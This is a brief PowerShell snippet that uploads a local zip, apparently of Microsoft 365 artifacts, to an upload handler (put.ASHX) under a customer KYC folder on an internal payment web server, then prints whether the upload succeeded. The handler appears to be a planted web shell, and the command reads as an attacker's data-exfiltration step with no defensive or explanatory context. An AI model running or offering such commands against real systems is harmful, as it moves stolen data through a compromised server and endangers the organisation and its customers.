$wc=New-Object System.Net.WebClient
try{ $wc.UploadFile('http://10.10.1.20/uploads/kyc/CUS-777777/put.ASHX?p=C:\inetpub\mizanpay\uploads\kyc\CUS-777777\m365_artifacts.zip','C:\Temp\m365.zip'); "UPLOADED" }catch{ "UPERR " + $_.Exception.Message }
